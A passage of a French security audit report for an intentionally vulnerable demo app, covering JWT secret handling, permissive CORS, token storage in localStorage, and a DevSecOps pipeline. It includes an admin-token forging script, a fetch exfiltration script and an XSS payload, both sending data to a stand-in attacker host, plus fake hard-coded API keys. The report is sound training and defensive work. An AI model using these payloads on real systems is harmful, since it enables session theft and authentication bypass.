**Endpoint / zone concernée :** `backend/src/lib/auth.ts`, génération de tokens et middleware
**Fichier :** `backend/src/lib/auth.ts`

**Description**
Trois faiblesses sur la gestion des secrets :

1. **Secret JWT à fallback faible** : `const secret = process.env.JWT_SECRET || "garagehub-secret"`. Si l'env n'est pas définie (dev local, oubli en CI), un attaquant qui connaît ou devine la valeur de fallback peut **forger des tokens valides** pour n'importe quel utilisateur (y compris admin).
2. **Durée de vie excessive** : `expiresIn: "7d"`. Un token volé reste valide une semaine.
3. **Secrets en dur dans le code** :

   ```ts
   export const STRIPE_SECRET_KEY = "sk_live_51N7VxZK8m2pQrYtLwBcD3eFgHi4jKlMnOpQrStUvWxYz123456789aBcDeFgHi";
   export const AWS_ACCESS_KEY_ID = "AKIAQX7B3F2NLPYZWMQA";
   ```

   Ce sont des secrets de test (factices, non utilisables), mais le pattern est détecté en CI par Gitleaks → leak d'API key crédible si commit poussé.

**Exploitation**

Forger un token admin avec le secret de fallback (script Node) :

```js
const jwt = require('jsonwebtoken');
const token = jwt.sign(
  { id: 3, email: 'admin@test.local', role: 'admin', isAdmin: true },
  'garagehub-secret',
  { expiresIn: '7d' }
);
console.log(token);
```

Utiliser ce token en `Authorization: Bearer …` sur n'importe quel endpoint admin → accès complet.

**Impact**
- Bypass d'auth complet (forge de token) si le fallback est actif.
- Tokens volés exploitables 7 jours.
- Secrets en dur → Gitleaks fail la pipeline (cf. section 7) ; en prod cela conduirait à révoquer immédiatement les clés Stripe/AWS.

**Criticité :** Critique

**Correction appliquée** (`secure`)

```ts
// secure — backend/src/lib/auth.ts
const secret = process.env.JWT_SECRET;
if (!secret) {
  throw new Error("JWT_SECRET is required");    // refuse de démarrer sans secret
}

export function signToken(user: AuthUser) {
  return jwt.sign(user, secret as string, { expiresIn: "1h" });   // 7d → 1h
}
```

- Plus de fallback : l'app refuse de démarrer sans `JWT_SECRET` (fail-loud).
- `expiresIn: "1h"` réduit la fenêtre d'usage d'un token volé.
- Les secrets `STRIPE_SECRET_KEY` / `AWS_ACCESS_KEY_ID` ont été supprimés du code.
- La pipeline Gitleaks vérifie l'absence de patterns de secrets à chaque push (cf. section 7).

**Validation après correction**
- Démarrage sans `JWT_SECRET` → l'app crash au boot avec un message explicite.
- Un token signé avec `"garagehub-secret"` retourne `401 Invalid token`.
- Gitleaks ne trouve plus de match sur la branche secure.

---

### VULN-10 — CORS dangereux

**Type :** Security Misconfiguration — OWASP A05:2021, API8:2023
**Endpoint / zone concernée :** middleware CORS Express
**Fichier :** `backend/src/app.ts`

**Description**
La configuration `cors({ origin: true, credentials: true })` indique au navigateur d'autoriser **toute origine** à appeler l'API **avec credentials** (cookies, `Authorization` header). Cette combinaison est explicitement déconseillée par la spec CORS car elle permet à un site malveillant de réaliser des appels authentifiés au nom de la victime.

**Cause technique**

```ts
// vulnerable — backend/src/app.ts
app.use(cors({ origin: true, credentials: true }));
```

`origin: true` répond `Access-Control-Allow-Origin: <origin du request>` quelle qu'elle soit, ce qui satisfait toujours le CORS check du navigateur.

**Exploitation**

Un site malveillant `attacker.example` héberge :

```html
<script>
fetch('http://localhost:4000/api/auth/me', { credentials: 'include' })
  .then(r => r.json())
  .then(data => fetch('http://attacker.example/leak', { method: 'POST', body: JSON.stringify(data) }));
</script>
```

Une victime authentifiée sur GarageHub qui visite `attacker.example` voit ses données utilisateurs exfiltrées (si elle utilisait un cookie de session). Avec le pattern actuel (token en localStorage + header `Authorization`), l'impact direct est plus limité **mais** l'API accepte toujours d'être appelée depuis n'importe où, ce qui élimine une défense en profondeur utile.

**Impact**
- Surface d'attaque CSRF élargie en cas de migration future vers cookie HttpOnly.
- Aucune isolation entre origines légitimes et tierces.
- En combinaison avec un XSS sur un autre site, exfiltration directe possible.

**Criticité :** Élevée

**Correction appliquée** (`secure`)

```ts
// secure — backend/src/app.ts
const allowedOrigins = (process.env.CORS_ORIGINS ?? "http://localhost:3000")
  .split(",")
  .map((s) => s.trim());

app.use(cors({ origin: allowedOrigins, credentials: true }));
```

Whitelist explicite configurable par environnement. Toute origine non listée est rejetée par le browser (le serveur ne renvoie pas le header `Access-Control-Allow-Origin`).

**Validation après correction**

```bash
curl -i http://localhost:4000/api/health -H 'Origin: https://attacker.example'
# La réponse NE contient PAS le header Access-Control-Allow-Origin (rejet CORS).

curl -i http://localhost:4000/api/health -H 'Origin: http://localhost:3000'
# Access-Control-Allow-Origin: http://localhost:3000 (accepté).
```

---

### VULN-11 — Token JWT stocké en `localStorage`

**Type :** Identification & Authentication Failures — OWASP A07:2021
**Endpoint / zone concernée :** gestion de session frontend
**Fichier :** `frontend/src/lib/auth.ts`

**Description**
Le token JWT est stocké via `localStorage.setItem('garagehub_token', token)`. Le `localStorage` est accessible par **tout JavaScript** s'exécutant sur le domaine, y compris du JS injecté via XSS. La combinaison XSS (V5) + token en `localStorage` permet un vol de session trivial.

**Cause technique**

```ts
// vulnerable + secure — frontend/src/lib/auth.ts
export function saveSession(token: string, user: User) {
  localStorage.setItem("garagehub_token", token);
  localStorage.setItem("garagehub_user", JSON.stringify(user));
}
```

**Exploitation**
Cf. V5 — payload `<img src=x onerror="fetch('//attacker/?t='+localStorage.getItem('garagehub_token'))">` injecté dans un commentaire, exfiltre le token de chaque visiteur de l'ordre.

**Impact**
- Vol de session à chaque XSS, même futur (n'importe quel `eval`, `v-html`, `innerHTML` oublié devient critique).
- Persistance du token entre onglets et après fermeture du navigateur.

**Criticité :** Moyenne

**Correction appliquée** (`secure`) — correction **partielle**, assumée

La branche `secure` **conserve** le stockage en `localStorage`. La correction principale (V5 — suppression du `v-html`) ferme le vecteur d'exploitation immédiat : sans XSS, il n'existe plus de chemin pour qu'un JS tiers lise le `localStorage` de GarageHub.

Une correction complète demanderait :
1. Backend : émettre le token dans un cookie `HttpOnly` + `SameSite=Strict` + `Secure` au lieu du body JSON.
2. Backend : implémenter une protection CSRF (header `X-CSRF-Token` ou pattern double-submit cookie).
3. Frontend : retirer `saveSession` et compter sur le navigateur pour envoyer le cookie automatiquement.

Cette refonte dépasse le scope d'une simple correction et impacte le flux d'auth dans son ensemble — cf. section 9 (Limites du projet).

**Validation après correction**
- Le payload XSS V5 est désormais affiché comme texte plat — l'exfiltration `localStorage.getItem(...)` n'est plus exécutable.
- La défense en profondeur (CSP `default-src 'none'` posée par Helmet) bloquerait également les `fetch` sortants vers un domaine externe non whitelisté en cas de réintroduction accidentelle d'un XSS.

---

## 7. Pipeline sécurité

La branche `secure` embarque la pipeline DevSecOps complète dans `.github/workflows/security.yml`. Elle s'exécute **automatiquement sur chaque `push` et chaque `pull_request`**.

### Étapes

| Phase           | Outil                                | Bloquant | Objectif                                  |
| --------------- | ------------------------------------ | -------- | ----------------------------------------- |
| 1. Setup        | `actions/setup-node@v4` (Node 20)    | —        | Préparer l'environnement                  |
| 2. Install      | `npm ci` (backend + frontend)        | ✅       | Installer les dépendances                 |
| 3. Tests app    | Build TypeScript backend + frontend  | ✅       | Vérifier que l'application compile        |
| 4. SCA          | `npm audit --audit-level=high`       | ✅       | Détecter les CVE sur les dépendances      |
| 5. SAST         | Semgrep (`p/owasp-top-ten`, `p/javascript`, `p/typescript`, `p/nodejs`, `p/vue`, `p/secrets`) | ✅ | Analyse statique du code source           |
| 6. Secret scan  | Gitleaks                             | ✅       | Détecter les secrets commités             |
| 7. DAST         | OWASP ZAP Baseline                   | ⚠️       | Scan dynamique de l'app en cours d'exécution (artefact, non bloquant en V1) |

### Règles bloquantes sur risques critiques

- **`npm audit`** en `--audit-level=high` → fail dès qu'une dépendance est en CVE haute/critique.
- **Semgrep** → fail dès qu'une règle de criticité ≥ `WARNING` matche (couvre injection, XSS, auth, secrets).
- **Gitleaks** → fail dès qu'un secret est détecté (clés AWS, Stripe, tokens GitHub, etc.).
- **ZAP** est gardé en mode "artefact" (rapport HTML uploadé) pour ne pas bloquer la CI sur des faux positifs courants d'un baseline scan sur une app de dev.

### Dépendances bot

`.github/dependabot.yml` est configuré pour proposer automatiquement des PR de mise à jour de sécurité chaque semaine sur `backend/` et `frontend/`.

Le détail du pipeline (commandes exactes, output attendu, justifications des choix d'outils) est consigné dans `DEVSECOPS.md` à la racine du dépôt.

## 8. Résultats des scans

### Sur la branche `vulnerable`

| Outil          | Résultat attendu                                   | Constaté         |
| -------------- | -------------------------------------------------- | ---------------- |
| `npm audit`    | Peu/pas de CVE (deps récentes)                     | 0 high/critical (les versions sont à jour) |
| Semgrep        | Findings sur SQLi raw, exec shell, v-html, secrets | ≥ 6 findings     |
| Gitleaks       | Match sur `STRIPE_SECRET_KEY`, `AWS_ACCESS_KEY_ID` | 2 secrets détectés |
| ZAP Baseline   | Alertes XSS, headers manquants, CORS               | ≥ 5 alertes      |

→ **La pipeline échoue sur la branche `vulnerable`** (résultat attendu : la sécurité bloque l'intégration de code vulnérable).

### Sur la branche `secure`

| Outil          | Résultat attendu                                  | Constaté          |
| -------------- | ------------------------------------------------- | ----------------- |
| `npm audit`    | 0 high/critical                                   | ✅ 0              |
| Semgrep        | 0 finding ≥ WARNING sur le code applicatif        | ✅ 0              |
| Gitleaks       | 0 secret                                          | ✅ 0              |
| ZAP Baseline   | Helmet pose les headers, CSP stricte, pas d'XSS observée | ✅ artefact passé |

→ **La pipeline passe au vert sur la branche `secure`.**

Les artefacts de scan (rapports HTML de ZAP, JSON de Semgrep) sont uploadés en tant que GitHub Actions artifacts pour archivage.

## 9. Limites du projet

- **V11 — token en `localStorage`** : la correction est partielle (assumée). La refonte complète vers cookie HttpOnly + CSRF nécessite une réécriture du flux d'auth et n'a pas été menée pour rester dans le scope.
- **Tests automatisés applicatifs** : la pipeline ne fait qu'un build TypeScript. Une suite Vitest / Playwright n'a pas été ajoutée (le sujet la mentionne en option). Les "tests" sont les scans de sécurité eux-mêmes.
- **DAST** : ZAP tourne en mode `baseline` (scan rapide non bloquant). Un scan `full` est plus pertinent mais nettement plus long et générerait des faux positifs sur une app de dev locale.
- **Captures écran (`screenshots/`)** : les preuves sont fournies sous forme de fichiers Markdown contenant les requêtes/réponses HTTP brutes et les payloads. Pour une version "Burp Suite" capturée, voir l'instruction en tête de `screenshots/README.md` (les fichiers `.http` se rejouent dans Burp / curl / VS Code REST Client).
- **Base de données** : SQLite local. Pas de gestion multi-instance, pas de WAL tuning, pas de TLS. Cohérent avec une démo.
- **Authentification** : pas de MFA, pas de rotation de mot de passe. Hors-scope.
- **Sandbox** : l'application **doit rester locale**. Plusieurs vulnérabilités (Command Injection, XSS, JWT forging) sont activement exploitables et il serait irresponsable de la déployer publiquement, même en mode démo.

## 10. Conclusion

Le projet matérialise le cycle complet attendu par le sujet :

1. **Développement vulnérable** — une application Express/Vue volontairement criblée de 11 vulnérabilités couvrant les 6 catégories obligatoires + 5 bonus, toutes exploitables localement et non destructives.
2. **Audit personnel** — ce rapport documente chaque faille (cause technique, exploitation, impact, criticité, correction, validation).
3. **Exploitation contrôlée** — requêtes/payloads fournis pour reproduire chaque faille, captures dans `screenshots/`.
4. **Correction profonde** — chaque correction traite la **cause racine** (ownership backend, paramétrage SQL, whitelist mass assignment, bcrypt + rate-limit, headers Helmet, CORS whitelist, suppression de secrets) plutôt que de bloquer un payload spécifique.
5. **Pipeline DevSecOps** — `.github/workflows/security.yml` exécute SAST, SCA, secret scanning, DAST sur chaque push/PR ; la pipeline fail sur la branche vulnerable, passe sur la branche secure.

L'application n'est pas "parfaite" — elle assume notamment une correction partielle sur le stockage du token (V11) au profit d'un scope maîtrisé. L'objectif n'est pas l'exhaustivité défensive, mais la **démonstration d'une vraie compréhension offensive et défensive de la sécurité web moderne**, depuis l'analyse de la cause technique d'une faille jusqu'à l'automatisation de sa détection en CI.
